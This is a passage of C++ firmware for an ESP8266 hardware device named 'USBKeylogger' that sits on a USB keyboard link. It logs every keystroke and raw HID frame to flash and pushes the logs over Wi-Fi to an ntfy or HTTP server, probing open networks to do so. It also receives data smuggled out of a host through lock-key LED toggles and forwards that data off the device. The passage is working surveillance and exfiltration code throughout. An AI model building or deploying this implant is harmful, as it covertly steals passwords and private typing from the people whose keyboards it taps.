    case 0x63: return "[Del]";      // KP.
    default:   return nullptr;
  }
}

// ── 下行接收解码器主体 ─────────────────────────────────────────────

// CRC8/SMBUS：poly 0x07, init 0x00, 无反射
static uint8_t ledRxCrc8(const uint8_t* data, size_t len) {
  uint8_t crc = 0;
  for (size_t i = 0; i < len; i++) {
    crc ^= data[i];
    for (uint8_t b = 0; b < 8; b++) {
      crc = (crc & 0x80) ? (uint8_t)((crc << 1) ^ 0x07) : (uint8_t)(crc << 1);
    }
  }
  return crc;
}

static void ledRxAbort() {
  lrState = LR_IDLE;
  lrZeroCount = 0;
}

// 日志文件超过 LED_RX_LOG_MAX 时保留后一半截断（经临时文件原子替换）
static void ledRxTruncateIfNeeded() {
  size_t sz = fileSizeOrZero(LED_RX_LOG_PATH);
  if (sz <= LED_RX_LOG_MAX) return;
  File in = LittleFS.open(LED_RX_LOG_PATH, "r");
  if (!in) return;
  size_t keep = LED_RX_LOG_MAX / 2;
  in.seek(sz - keep);
  while (in.available()) {          // 丢弃截断点所在的半行
    if (in.read() == '\n') break;
  }
  File out = LittleFS.open("/ledRx.tmp", "w");
  if (!out) { in.close(); return; }
  uint8_t buf[256];
  while (in.available()) {
    size_t n = in.read(buf, sizeof(buf));
    if (n == 0) break;
    out.write(buf, n);
  }
  in.close();
  out.close();
  LittleFS.remove(LED_RX_LOG_PATH);
  LittleFS.rename("/ledRx.tmp", LED_RX_LOG_PATH);
  LEDRX_LOG("[LEDRX] 日志截断，保留后 %u 字节", (unsigned)keep);
}

// 收到完整帧：始终计数；“仅同步三灯”模式下不写日志、不推送。
static void ledRxHandleFrame(const uint8_t* data, uint8_t len) {
  ledRxFramesOk++;
  lastLedFrameAt = millis();
  char hex[LED_RX_MAX_LEN * 2 + 1];
  char asc[LED_RX_MAX_LEN + 1];
  for (uint8_t i = 0; i < len; i++) {
    snprintf(hex + 2 * i, 3, "%02X", data[i]);
    asc[i] = (data[i] >= 0x20 && data[i] <= 0x7E) ? (char)data[i] : '.';
  }
  hex[2 * len] = '\0';
  asc[len] = '\0';

  char ts[64];
  time_t now = time(nullptr);
  if (now > 1577836800UL) {
    time_t local = now + tzOffsetSeconds();
    struct tm t;
    gmtime_r(&local, &t);
    char tz[16];
    tzLabel(tz, sizeof(tz));
    snprintf(ts, sizeof(ts), "%04d-%02d-%02d %02d:%02d:%02d %s",
             t.tm_year + 1900, t.tm_mon + 1, t.tm_mday,
             t.tm_hour, t.tm_min, t.tm_sec, tz);
  } else {
    snprintf(ts, sizeof(ts), "up %lus", millis() / 1000);
  }
  strncpy(lastLedFrameTimestamp, ts, sizeof(lastLedFrameTimestamp) - 1);
  lastLedFrameTimestamp[sizeof(lastLedFrameTimestamp) - 1] = '\0';
  if (cfg.led_rx_record != "1") {
    LEDRX_LOG("[LEDRX] 完整帧（仅同步模式，未保存） LEN=%u HEX=%s", (unsigned)len, hex);
    return;
  }

  ledRxSeq++;
  ledRxTruncateIfNeeded();
  File f = LittleFS.open(LED_RX_LOG_PATH, "a");
  if (f) {
    f.printf("[%s] #%lu LEN=%u HEX=%s ASCII=%s\n",
             ts, (unsigned long)ledRxSeq, (unsigned)len, hex, asc);
    f.close();
  }
  LEDRX_LOG("[LEDRX] 帧接收成功 #%lu LEN=%u HEX=%s",
            (unsigned long)ledRxSeq, (unsigned)len, hex);

  if (push_configured) {
    String line = "LED RX #" + String(ledRxSeq) + ": " + String(hex);
    if (!ledRxPushPending || ledRxPushText.length() == 0) {
      ledRxPushText = line;
    } else if (ledRxPushText.length() + line.length() + 1 <= 3072) {
      ledRxPushText += "\n";
      ledRxPushText += line;
    } else if (!ledRxPushText.endsWith("[queue full]")) {
      ledRxPushText += "\n[queue full]";
    }
    ledRxPushPending = true;
  }
}

// RECV 状态每凑齐 8 bit 输出一个字节。
// 帧布局：byteIdx 0=LEN，1..LEN=DATA，LEN+1=CRC，LEN+2=END(0x7E)
static void ledRxOnByte(uint8_t b) {
  LEDRX_LOG("[LEDRX] byte[%u]=%02X", (unsigned)lrByteIdx, b);
  if (lrByteIdx == 0) {
    if (b == 0 || b > LED_RX_MAX_LEN) {
      ledRxLenErr++;
      LEDRX_LOG("[LEDRX] LEN=%u 非法，丢弃（累计 %lu）", b, ledRxLenErr);
      ledRxAbort();
      return;
    }
    lrDataLen = b;
    lrFrame[0] = b;
    lrByteIdx = 1;
    return;
  }
  if (lrByteIdx <= lrDataLen) {               // DATA 字节
    lrFrame[lrByteIdx] = b;
    lrByteIdx++;
    return;
  }
  if (lrByteIdx == (uint8_t)(lrDataLen + 1)) { // CRC 字节
    uint8_t crc = ledRxCrc8(lrFrame, (size_t)lrDataLen + 1);  // 覆盖 LEN+DATA
    if (crc != b) {
      ledRxCrcErr++;
      LEDRX_LOG("[LEDRX] CRC 错误（帧内 %02X != 计算 %02X），累计 %lu",
                b, crc, ledRxCrcErr);
      ledRxAbort();
      return;
    }
    lrByteIdx++;
    return;
  }
  // END 字节
  if (b != 0x7E) {
    ledRxCrcErr++;
    LEDRX_LOG("[LEDRX] 结束字节 %02X != 7E，丢弃（累计 %lu）", b, ledRxCrcErr);
    ledRxAbort();
    return;
  }
  ledRxHandleFrame(lrFrame + 1, lrDataLen);
  ledRxAbort();
}

// 符号入口：LED 字节发生变化时调用。
// 每个符号时钟位必须翻转，否则视为用户手动按灯干扰 → 回 IDLE。
static void ledRxOnSymbol(uint8_t sample) {
  uint8_t lamps = ledRxLamps();
  uint8_t clkMask = (lamps == 3) ? 0x04 : 0x02;  // n=3 Scroll / n=2 Caps
  int clk     = (sample    & clkMask) != 0 ? 1 : 0;
  int prevClk = (lrLastByte & clkMask) != 0 ? 1 : 0;
  if (clk == prevClk) {
    ledRxJamErr++;
    LEDRX_LOG("[LEDRX] 时钟位未翻转（干扰符号），回 IDLE（累计 %lu）", ledRxJamErr);
    lrLastByte = sample;
    ledRxAbort();
    return;
  }
  lrLastByte = sample;
  lrLastSymbolAt = millis();

  // 提取数据位（LSB 优先：bit0=Num，bit1=Caps（仅 3 灯））
  uint8_t dataBits = lamps - 1;
  uint8_t data = (dataBits == 2) ? (sample & 0x03) : (sample & 0x01);

  if (lrState == LR_IDLE) {
    if (data == 0) {
      lrZeroCount++;
      if (lrZeroCount == LED_RX_PREAMBLE_MIN) {
        lrState = LR_ARMED;
        lrWindow = 0;
        LEDRX_LOG("[LEDRX] 前导锁定（%u 符号），等待起始字节", (unsigned)lrZeroCount);
      }
    } else {
      lrZeroCount = 0;    // 孤立非零符号凑不齐前导，不会误触发
    }
    return;
  }

  if (lrState == LR_ARMED) {
    // 滑窗查找 0x7E 完成字节对齐：前导全 0，首个 1 位只可能来自 0x7E，
    // 其比特型（LSB 优先 0111 1110）在窗口中唯一匹配一次
    for (uint8_t k = 0; k < dataBits; k++) {
      lrWindow = (uint8_t)((lrWindow << 1) | ((data >> k) & 1));
    }
    if (lrWindow == 0x7E) {
      lrState = LR_RECV;
      lrBitAcc = 0;
      lrBitCount = 0;
      lrByteIdx = 0;
      lrDataLen = 0;
      LEDRX_LOG("[LEDRX] 起始字节 0x7E 对齐，开始组帧");
    }
    return;
  }

  // LR_RECV：数据位 LSB 优先拼成比特流，每 8 bit 一个字节
  for (uint8_t k = 0; k < dataBits; k++) {
    lrBitAcc |= (uint8_t)(((data >> k) & 1) << lrBitCount);
    lrBitCount++;
    if (lrBitCount == 8) {
      lrBitCount = 0;
      uint8_t b = lrBitAcc;
      lrBitAcc = 0;
      ledRxOnByte(b);
      if (lrState != LR_RECV) return;   // 帧结束/中止，停止继续喂位
    }
  }
}

// 下行 UART 字节流 → 0x12 帧 Byte[7] 的 LED 采样
static void ledRxOnUartByte(uint8_t b) {
  switch (luState) {
    case LU_SYNC1:
      if (b == 0x57) luState = LU_SYNC2;
      break;
    case LU_SYNC2:
      if (b == 0xAB)      luState = LU_CMD;
      else if (b != 0x57) luState = LU_SYNC1;
      break;
    case LU_CMD:
      if (b == 0x12) { luIdx = 0; luState = LU_READ12; }
      else if (b == 0x82) { luSkip = 1; luState = LU_SKIP; }  // 57 AB 82 xx 共 4 字节
      else if (b == 0x80 || b == 0x81 || b == 0x83 || b == 0x85 ||
               b == 0x86 || b == 0x87 || b == 0x88) luState = LU_LEN;
      else if (b == 0x57) luState = LU_SYNC2;
      else                luState = LU_SYNC1;
      break;
    case LU_LEN:
      if (b > 60) luState = LU_SYNC1;   // 长度异常视为误同步
      else if (b == 0) luState = LU_SYNC1;
      else { luSkip = b; luState = LU_SKIP; }
      break;
    case LU_SKIP:
      if (--luSkip == 0) luState = LU_SYNC1;
      break;
    case LU_READ12:
      luBuf[luIdx++] = b;
      if (luIdx >= 8) {                 // 收齐 Byte[3..10]，Byte[7] = luBuf[4]
        diagRecordFrame(true, 0x12, luBuf, 8);
        uint8_t sample = luBuf[4] & 0x07;
        ledRxSyncLockKeys(sample);      // 锁定键纠偏（解码会话激活时内部跳过）
        if (!lrByteSeen) {              // 首个字节仅建立去重基线
          lrByteSeen = true;
          lrLastByte = sample;
        } else if (sample != lrLastByte) {
          ledRxOnSymbol(sample);        // LED 字节变化 = 一个新符号
        }
        luState = LU_SYNC1;
      }
      break;
  }
}

void ledRxLoadStats() {
  File f = LittleFS.open("/ledRx.stats", "r");
  if (f) {
    ledRxFramesOk = f.parseInt();
    ledRxCrcErr = f.parseInt();
    ledRxLenErr = f.parseInt();
    ledRxJamErr = f.parseInt();
    ledRxTimeouts = f.parseInt();
    ledRxSeq = (uint32_t)f.parseInt();
    f.close();
  } else {
    f = LittleFS.open("/ledRx.seq", "r");
    if (f) { ledRxSeq = (uint32_t)f.parseInt(); f.close(); }
  }
}

void ledRxPersistStats(bool force = false) {
  static unsigned long lastAt = 0;
  static uint32_t saved[6] = {0};
  uint32_t current[6] = {ledRxFramesOk, ledRxCrcErr, ledRxLenErr,
                         ledRxJamErr, ledRxTimeouts, ledRxSeq};
  unsigned long now = millis();
  if (!force && now - lastAt < 60000UL) return;
  bool changed = force;
  for (uint8_t i = 0; i < 6; i++) if (current[i] != saved[i]) changed = true;
  lastAt = now;
  if (!changed) return;
  File f = LittleFS.open("/ledRxStats.tmp", "w");
  if (!f) return;
  for (uint8_t i = 0; i < 6; i++) {
    if (i) f.print(',');
    f.print(current[i]);
  }
  f.close();
  if (LittleFS.exists("/ledRx.stats")) LittleFS.remove("/ledRx.stats");
  if (LittleFS.rename("/ledRxStats.tmp", "/ledRx.stats")) {
    for (uint8_t i = 0; i < 6; i++) saved[i] = current[i];
  }
}

// 非阻塞处理：loop() 中调用
void processLedRxBytes() {
  while (ledSerial.available() > 0) {
    lastLedByteAt = millis();
    ledRxOnUartByte((uint8_t)ledSerial.read());
  }
  if (lrState != LR_IDLE && millis() - lrLastSymbolAt > LED_RX_SYMBOL_TIMEOUT_MS) {
    ledRxTimeouts++;
    LEDRX_LOG("[LEDRX] 会话超时回 IDLE（累计 %lu）", ledRxTimeouts);
    ledRxAbort();
  }
  ledRxPersistStats();
}

void ledRxSetup() {
  pinMode(LED_RX_PIN, INPUT_PULLUP);
  ledSerial.begin(115200, SWSERIAL_8N1, LED_RX_PIN, -1);
  ledRxLoadStats();
  if (!LittleFS.exists("/ledRx.stats") && LittleFS.exists("/ledRx.seq")) ledRxPersistStats(true);
  BOOT_LOG("[BOOT] LED RX: GPIO%d @115200 8N1（锁定键同步+下行接收）", LED_RX_PIN);
}

// LED RX 帧推送：发送成功后才移除队列，失败按指数退避重试。
static void ledRxDoPush() {
  if (!ledRxPushPending) return;
  String payload;
  if (!encryptPayload((const uint8_t*)ledRxPushText.c_str(),
                      ledRxPushText.length(), payload)) {
    if (ledRxPushFailures < 8) ledRxPushFailures++;
    ledRxPushNextAt = millis() + pushRetryDelay(ledRxPushFailures);
    LEDRX_LOG("[LEDRX] 推送加密失败，保留队列");
    return;
  }
  String hmac = payloadHmacSha256((const uint8_t*)ledRxPushText.c_str(), ledRxPushText.length());
  bool ok = false;
  if      (cfg.push_mode == "1") ok = pushViaNtfy(payload, hmac);
  else if (cfg.push_mode == "2") ok = pushViaHTTP(payload, hmac);
  if (ok) {
    ledRxPushPending = false;
    ledRxPushText = "";
    ledRxPushFailures = 0;
    ledRxPushNextAt = 0;
  } else {
    if (ledRxPushFailures < 8) ledRxPushFailures++;
    ledRxPushNextAt = millis() + pushRetryDelay(ledRxPushFailures);
  }
  LEDRX_LOG("[LEDRX] 推送%s", ok ? "成功" : "失败，稍后重试");
}

// /ledrx 页面用：解码器状态（中文）
String ledRxStateText() {
  if (lrState == LR_RECV) {
    char buf[48];
    snprintf(buf, sizeof(buf), "接收中（第 %u/%u 字节）",
             (unsigned)lrByteIdx, (unsigned)(lrDataLen + 3));
    return String(buf);
  }
  if (lrState == LR_ARMED) return "已锁定（等待起始字节）";
  if (lrZeroCount > 0) {
    return "空闲（前导 " + String(lrZeroCount) + "/" + String(LED_RX_PREAMBLE_MIN) + "）";
  }
  return "空闲（等待前导）";
}

// /ledrx 页面用：三个锁定键当前状态（中文），未接入显示 未接入
String ledRxLockKeyText() {
  if (!ledSeen) return "未接入";
  String s = "Num ";
  s += ledNumOn ? "亮" : "灭";
  s += " / Caps ";
  s += ledCapsOn ? "亮" : "灭";
  s += " / Scroll ";
  s += ledScrollOn ? "亮" : "灭";
  return s;
}

#endif // LED_RX_ENABLE

void setup() {
  Serial.setRxBufferSize(512);
  Serial.begin(115200);
  Serial.setDebugOutput(false);

  // [FIX 2026-07] 已删除 resetCH9350() 的 GPIO0 脉冲操作:
  // 实际硬件 GPIO0 未连接 CH9350 RST(见文件顶部修正说明),无需也不应操作。

  BOOT_LOG("\n[BOOT] USBKeylogger %s starting...", Version);
  BOOT_LOG("[BOOT] ChipID=%08X  Flash(real)=%u bytes  CPU=%uMHz",
           ESP.getChipId(), ESP.getFlashChipRealSize(), ESP.getCpuFreqMHz());

  // Enable 8-second watchdog; loop() must not block longer than this.
  ESP.wdtEnable(WDTO_8S);
  if (!LittleFS.begin()) {
    delay(200);
    if (!LittleFS.begin()) {
      // Two mount attempts failed — likely SPIFFS→LittleFS migration or
      // genuinely corrupt FS. Format as last resort.
      LittleFS.format();
      LittleFS.begin();
    }
  }
  LittleFS.info(fsInfo);
  BOOT_LOG("[BOOT] LittleFS mounted: total=%u bytes", fsInfo.totalBytes);
  // Clean up stale temp file from interrupted config write
  if (LittleFS.exists("/config.tmp")) LittleFS.remove("/config.tmp");

  // ── 快速断电恢复：启动计数器 ─────────────────────────────────────
  // 每次开机 /boot.cnt +1；若计数达到 RECOVERY_BOOT_THRESHOLD，说明用户
  // 连续快速断电重插（loop() 会在稳定运行 RECOVERY_STABLE_MS 后清零），
  // 判定为恢复操作：删除 config.json 使热点/Web 登录回默认，计数归零。
  // 只删配置——键盘记录、推送状态、/fw_ver.txt 及其他文件全部保留。
  {
    int bootCnt = 0;
    if (LittleFS.exists("/boot.cnt")) {
      File bf = LittleFS.open("/boot.cnt", "r");
      if (bf) { bootCnt = bf.parseInt(); bf.close(); }
    }
    bootCnt++;
    if (bootCnt >= RECOVERY_BOOT_THRESHOLD) {
      if (LittleFS.exists(configFile_Path)) LittleFS.remove(configFile_Path);
      bootCnt = 0;
      BOOT_LOG("[BOOT] 快速断电恢复触发：已删除 config.json，热点/Web 登录恢复默认（键盘记录保留）");
    }
    File bf = LittleFS.open("/boot.cnt", "w");
    if (bf) { bf.print(bootCnt); bf.close(); }
  }

  // ── Firmware version gate ────────────────────────────────────────────────
  // On first flash or upgrade from a different version, wipe all user data
  // (config, logs, push state) so the device starts fresh.  This prevents
  // stale config from a previous firmware layout causing unexpected behaviour.
  {
    bool versionMatch = false;
    if (LittleFS.exists(versionFile_Path)) {
      File vf = LittleFS.open(versionFile_Path, "r");
      if (vf) {
        String stored;
        stored.reserve(8);
        while (vf.available()) stored += (char)vf.read();
        vf.close();
        stored.trim();
        versionMatch = (stored == Version);
      }
    }
    if (!versionMatch) {
      // Wipe everything: config, push state, all log slots, legacy files
      if (LittleFS.exists(configFile_Path)) LittleFS.remove(configFile_Path);
      if (LittleFS.exists(pushStatePath))   LittleFS.remove(pushStatePath);
      char slotBuf[SLOT_PATH_SIZE];
      for (int s = 0; s < LOG_SLOT_COUNT; s++) {
        slotPath(s, slotBuf);
        if (LittleFS.exists(slotBuf)) LittleFS.remove(slotBuf);
      }
      if (LittleFS.exists("/keyLog.old.txt")) LittleFS.remove("/keyLog.old.txt");
      if (LittleFS.exists(probeSavedPath))   LittleFS.remove(probeSavedPath);
      // Write the current version so subsequent boots skip the wipe
      File vf = LittleFS.open(versionFile_Path, "w");
      if (vf) { vf.print(Version); vf.close(); }
    }
  }

  // Auto-size the log slots: reserve max(16KB, 5%) for config/FS overhead,
  // split the remainder evenly between LOG_SLOT_COUNT rotation slots.
  size_t reserved = fsInfo.totalBytes / 20;
  if (reserved < minReservedBytes) reserved = minReservedBytes;
  if (fsInfo.totalBytes > reserved) {
    maxActiveLogSize = (fsInfo.totalBytes - reserved) / LOG_SLOT_COUNT;
  }

  logSessionID = randomHex(4);
  loadKeyStats();
  logFile = LittleFS.open(logFile_Path, "a+");
  logFile.printf("\n\n== Boot S=%s ==\n", logSessionID.c_str());

  if (!LittleFS.exists(configFile_Path)){ // If the configuration file does not exist, write out the default cfg
    // Generate a unique SSID on the first boot
    String uniqueID = currentUniqueID(); // Get the last 6 characters of the MAC address
    cfg.AP_SSID += "_";
    cfg.AP_SSID += uniqueID;
    cfg.setup_complete = "0";
    applyGeneratedPushDefaults(uniqueID);
    writeConfigFile();
  }
  else{ // If a configuration file exists, read it to override the default cfg
    if (loadConfigFile() || loadConfigFile()) {  // retry once on transient read error
      bool migrated = false;
      if (cfg.push_mode == "3" && cfg.push_url.length() > 0) {
        cfg.push_mode = "2"; // previous encrypted builds used mode 3 for Custom HTTP
        migrated = true;
      } else if (cfg.push_mode == "2" && cfg.push_url.length() == 0) {
        cfg.push_mode = "0";
        migrated = true;
      }
      migrated = applyGeneratedPushDefaults(currentUniqueID()) || migrated;
      if (migrated) writeConfigFile();
    }else{
      // Config file is corrupt (e.g. interrupted write). Fall back to
      // defaults instead of deleting and restarting, to avoid a boot loop.
      cfg = ::Config();  // "::" 消除与 EspSoftwareSerial::Config 枚举的歧义
      String uniqueID = currentUniqueID();
      cfg.AP_SSID += "_";
      cfg.AP_SSID += uniqueID;
      cfg.setup_complete = "0";
      applyGeneratedPushDefaults(uniqueID);
      writeConfigFile();
    }
  }
  STA_configured = anyStaConfigured();
  push_configured = currentPushConfigured();
  pushLastResult = push_configured ? "等待中" : "已禁用";
  // “开机全量推送”保留原有行为；关闭时从上次成功确认的文件偏移续传。
  pushPending = push_configured;
  if (cfg.push_boot == "1" || !loadPushState()) {
    pushSlot = oldestExistingLogSlot();
    pushOffset = 0;
    savePushState();
  }
  lastScheduledPushAt = millis();
  pushSessionID = randomHex(4);   // 8-char hex tag for this boot cycle

#if LED_RX_ENABLE
  ledRxSetup();
#endif

  startWiFi();
  BOOT_LOG("[BOOT] WiFi AP started: SSID=%s  IP=%s",
           cfg.AP_SSID.c_str(), WiFi.softAPIP().toString().c_str());
  webCsrfToken = randomHex(16);
  startWebInterface();

  // Advertise usbkeylogger.local for browser access.
  if (MDNS.begin("usbkeylogger")) {
    MDNS.addService("http", "tcp", 80);
  }
  BOOT_LOG("[BOOT] setup done. 手机搜索热点 %s 密码 %s",
           cfg.AP_SSID.c_str(), cfg.AP_password.c_str());
}

void loop() {
  if (rebootFlag) {
#if LED_RX_ENABLE
    if (!factoryResetPending) ledRxPersistStats(true);
#endif
    logFile.print("\n");
    logFile.close();
    yield();
    delay(100);
    ESP.restart();
  }

  if (bootRecoveryWindow && millis() > 120000) bootRecoveryWindow = false;

  // 快速断电恢复计数器：稳定运行 RECOVERY_STABLE_MS 后一次性清零 /boot.cnt
  {
    static bool bootCntCleared = false;
    if (!bootCntCleared && millis() > RECOVERY_STABLE_MS) {
      bootCntCleared = true;
      File bf = LittleFS.open("/boot.cnt", "w");
      if (bf) { bf.print(0); bf.close(); }
    }
  }

  processWifiTasks();
  if (STA_configured && wifiTestPhase != WIFI_TEST_START &&
      wifiTestPhase != WIFI_TEST_CONNECTING && wifiScanState != 1 &&
      wifiScanState != 3 && probePhase == PROBE_IDLE) {
    unsigned long currentMillis = millis();
    if (WiFi.status() != WL_CONNECTED) {
      wifiPriorityCheckAt = currentMillis;
      if (currentMillis - lastReconnectAttempt >= reconnectInterval) {
        lastReconnectAttempt = currentMillis;
        connectStaSlot(nextStaSlot(wifiReconnectSlot));
      }
    } else {
      if (wifiPriorityCheckAt == 0) wifiPriorityCheckAt = currentMillis;
      if (activeStaSlot != 0 && staSlotConfigured(0) &&
          currentMillis - wifiPriorityCheckAt >= 600000UL) {
        wifiPriorityCheckAt = currentMillis;
        connectStaSlot(0);
      }
    }
  }

  // CH9350 protocol parsing - always runs, regardless of Wi-Fi state
  processSerialBytes();

#if LED_RX_ENABLE
  // 下行 UART → 0x12 帧 LED 字节 → 锁定键状态同步，非阻塞
  processLedRxBytes();
#endif

  // Maintain mDNS responder for usbkeylogger.local
  MDNS.update();

  // Periodic flush so recent keys survive sudden power loss. writeAsciiLog()
  // re-arms pushPending for every new record; the actual send waits for 5 s idle.
  if (logDirty && millis() - lastFlushTime >= flushInterval) {
    logFile.flush();
    logDirty = false;
    lastFlushTime = millis();
  }

  // Periodic log rotation
  if (millis() - lastRotationCheck >= rotationCheckInterval) {
    lastRotationCheck = millis();
    rotateLogIfNeeded();
  }

  // NTP time sync: append timestamp after the "Boot" marker written in setup().
  if (!ntpSynced) {
    if (WiFi.status() == WL_CONNECTED) {
      if (!ntpConfigured) {
        configTime(0, 0, cfg.ntp_server.c_str(), "time.nist.gov", "time.cloudflare.com");
        ntpConfigured = true;
      }
      time_t now = time(nullptr);
      if (now > 1577836800UL) {
        time_t local = now + tzOffsetSeconds();
        struct tm t;
        gmtime_r(&local, &t);
        char tz[16];
        tzLabel(tz, sizeof(tz));
        char buf[64];
        snprintf(buf, sizeof(buf),
                 "== NTP: %04d-%02d-%02d %02d:%02d:%02d %s ==\n",
                 t.tm_year + 1900, t.tm_mon + 1, t.tm_mday,
                 t.tm_hour, t.tm_min, t.tm_sec, tz);
        writeAsciiLog(buf);
        logDirty = true;
        ntpSynced = true;
      }
    }
    if (!ntpSynced && millis() > 30000) {
      if (cfg.wifi_probe != "1" || !push_configured)
        ntpSynced = true;  // no internet path available, give up
    }
  }

  // Deferred push-test: /pushTest handler cannot call pushViaNtfy() directly
  // because it runs inside an AsyncTCP lwIP callback where blocking outbound
  // TCP deadlocks the stack.  The handler sets pushTestPending and returns
  // immediately; loop() runs the real test here and sets pushTestDone.
  if (pushTestPending && !pushTestDone) {
    sendPushTestPayload();
    pushTestDone    = true;
    pushTestPending = false;
  }

#if LED_RX_ENABLE
  if (ledRxPushPending && push_configured && !otaInProgress &&
      WiFi.status() == WL_CONNECTED && (long)(millis() - ledRxPushNextAt) >= 0) {
    ledRxDoPush();
  }
#endif

  // Open-WiFi auto-probe shares the radio with manual scan/test.
  if (wifiScanState == 0 &&
      wifiTestPhase != WIFI_TEST_START && wifiTestPhase != WIFI_TEST_CONNECTING) {
    runOpenWifiProbe();
  }

  // Scheduled push: re-arm full push at the configured interval
  if (push_configured && !pushPending) {
    int intervalMin = atoi(cfg.push_interval.c_str());
    if (intervalMin > 0) {
      unsigned long intervalMs = (unsigned long)intervalMin * 60000UL;
      if (millis() - lastScheduledPushAt >= intervalMs) {
        resetPushStateForRepush();
        lastScheduledPushAt = millis();
      }
    }
  }

  // Send only bytes after the last acknowledged offset. New writes arriving
  // during an HTTP request keep pushPending set for a following incremental push.
  if (push_configured && pushPending && !otaInProgress) {
    unsigned long now = millis();
    if (WiFi.status() != WL_CONNECTED) {
      pushLastResult = "等待 STA Wi-Fi 连接";
    } else if ((long)(now - nextPushAttemptAt) < 0) {
      unsigned long secondsLeft = (nextPushAttemptAt - now + 999) / 1000;
      pushLastResult = "还有 " + String(secondsLeft) + " 秒重试";
    } else if (lastLogWriteAt != 0 && now - lastLogWriteAt < logQuietBeforePush) {
      pushLastResult = "等待按键空闲 5 秒";
    } else {
      PushResult r = pushOneChunk();
      if (r == PUSH_DONE) {
        pushFailureCount = 0;
        nextPushAttemptAt = 0;
        lastScheduledPushAt = millis();
      } else if (r == PUSH_MORE) {
        nextPushAttemptAt = 0;
      } else if (r == PUSH_ERROR) {
        if (pushFailureCount < 8) pushFailureCount++;
        nextPushAttemptAt = now + pushRetryDelay(pushFailureCount);
      }
    }
  }

  updateHealthAlerts();
  if (healthAlertPushPending && push_configured && !pushPending && !otaInProgress &&
      WiFi.status() == WL_CONNECTED && (long)(millis() - healthAlertNextAt) >= 0) {
    sendHealthAlertPush();
  }

  if (millis() - lastKeyStatsSaveAt >= 60000UL) {
    rollKeyStatsDayIfNeeded();
    if (keyStatsDirty) saveKeyStats();
    else lastKeyStatsSaveAt = millis();
  }

  // Keep the hardware watchdog happy; the SDK also feeds it during yield()/delay().
  ESP.wdtFeed();
}

String currentKeyStatsDay() {
  time_t now = time(nullptr);
  if (now > 1577836800UL) {
    time_t local = now + tzOffsetSeconds();
    struct tm t;
    gmtime_r(&local, &t);
    char buf[32];
    snprintf(buf, sizeof(buf), "%04d-%02d-%02d", t.tm_year + 1900, t.tm_mon + 1, t.tm_mday);
    return String(buf);
  }
  return "up-" + String(millis() / 86400000UL);
}

void rollKeyStatsDayIfNeeded() {
  String day = currentKeyStatsDay();
  if (keyStatsDay == day) return;
  keyStatsDay = day;
  keyStatsToday = 0;
  keyStatsActiveToday = 0;
  keyStatsDirty = true;
}

void saveKeyStats() {
  rollKeyStatsDayIfNeeded();
  File file = LittleFS.open("/keyStats.tmp", "w");
  if (!file) return;
  file.printf("%s,%lu,%lu,%lu,%lu\n", keyStatsDay.c_str(),
              (unsigned long)keyStatsToday, (unsigned long)keyStatsActiveToday,
              (unsigned long)keyStatsTotal, (unsigned long)keyStatsActiveTotal);
  file.close();
  if (LittleFS.exists(keyStatsPath)) LittleFS.remove(keyStatsPath);
  if (LittleFS.rename("/keyStats.tmp", keyStatsPath)) {
    keyStatsDirty = false;
    lastKeyStatsSaveAt = millis();
  }
}

void loadKeyStats() {
  keyStatsDay = currentKeyStatsDay();
  File file = LittleFS.open(keyStatsPath, "r");
  if (!file) return;
  String day = file.readStringUntil(',');
  String today = file.readStringUntil(',');
  String active = file.readStringUntil(',');
  String total = file.readStringUntil(',');
  String activeTotal = file.readStringUntil('\n');
  file.close();
  keyStatsDay = day;
  keyStatsToday = (uint32_t)today.toInt();
  keyStatsActiveToday = (uint32_t)active.toInt();
  keyStatsTotal = (uint32_t)total.toInt();
  keyStatsActiveTotal = (uint32_t)activeTotal.toInt();
  rollKeyStatsDayIfNeeded();
}

void resetKeyStats() {
  keyStatsDay = currentKeyStatsDay();
  keyStatsToday = 0;
  keyStatsActiveToday = 0;
  keyStatsTotal = 0;
  keyStatsActiveTotal = 0;
  lastKeyActivityAt = 0;
  keyStatsDirty = true;
  saveKeyStats();
}

void formatLogTimestamp(char* buf, size_t size) {
  time_t now = time(nullptr);
  if (now > 1577836800UL) {
    time_t local = now + tzOffsetSeconds();
    struct tm t;
    gmtime_r(&local, &t);
    char tz[16];
    tzLabel(tz, sizeof(tz));
    snprintf(buf, size, "%04d-%02d-%02d %02d:%02d:%02d %s",
             t.tm_year + 1900, t.tm_mon + 1, t.tm_mday,
             t.tm_hour, t.tm_min, t.tm_sec, tz);
  } else {
    snprintf(buf, size, "up %lus", millis() / 1000);
  }
}

void recordLogEvent(const char* text) {
  if (!text || !*text || cfg.log_mode == "2") return;
  unsigned long now = millis();
  if (lastRecordedEventAt != 0 && now - lastRecordedEventAt >= logIdleGapMs) {
    char idle[64];
    snprintf(idle, sizeof(idle), "\n== Idle %lus ==\n", (now - lastRecordedEventAt) / 1000);
    writeAsciiLog(idle);
  }
  if (cfg.log_mode == "1") {
    char ts[64];
    char prefix[112];
    formatLogTimestamp(ts, sizeof(ts));
    snprintf(prefix, sizeof(prefix), "[%s][S=%s] ", ts, logSessionID.c_str());
    writeAsciiLog(prefix);
  }
  writeAsciiLog(text);
  if (cfg.log_mode == "1") {
    size_t len = strlen(text);
    if (len == 0 || text[len - 1] != '\n') writeAsciiLog("\n");
  }
  lastRecordedEventAt = now;
  logDirty = true;
}

void recordRawHidFrame(const uint8_t* hid) {
  char ts[64];
  char line[192];
  formatLogTimestamp(ts, sizeof(ts));
  snprintf(line, sizeof(line), "[%s][S=%s][HID] %02X %02X %02X %02X %02X %02X %02X %02X\n",
           ts, logSessionID.c_str(), hid[0], hid[1], hid[2], hid[3], hid[4], hid[5], hid[6], hid[7]);
  writeAsciiLog(line);
  logDirty = true;
}

uint8_t countNewKeyPresses(const uint8_t* oldReport, const uint8_t* newReport) {
  uint8_t count = 0;
  uint8_t rising = newReport[0] & ~oldReport[0];
  for (uint8_t i = 0; i < 8; i++) if (rising & (1 << i)) count++;
  for (uint8_t i = 2; i < 8; i++) {
    uint8_t code = newReport[i];
    if (code && !hidReportHasKey(oldReport, code)) count++;
  }
  return count;
}

void updateKeyActivity(uint8_t count) {
  if (count == 0) return;
  rollKeyStatsDayIfNeeded();
  unsigned long now = millis();
  unsigned long activeDelta = 0;
  if (lastKeyActivityAt == 0) activeDelta = 1;
  else if (now - lastKeyActivityAt <= 60000UL) activeDelta = (now - lastKeyActivityAt) / 1000;
  lastKeyActivityAt = now;
  keyStatsToday += count;
  keyStatsTotal += count;
  keyStatsActiveToday += activeDelta;
  keyStatsActiveTotal += activeDelta;
  keyStatsDirty = true;
}

void acceptPendingHidFrame(uint8_t* hid, Ch9350Parser& p) {
  if (!hidReportLooksValid(hid)) {
    p.droppedHidFrames++;
    return;
  }
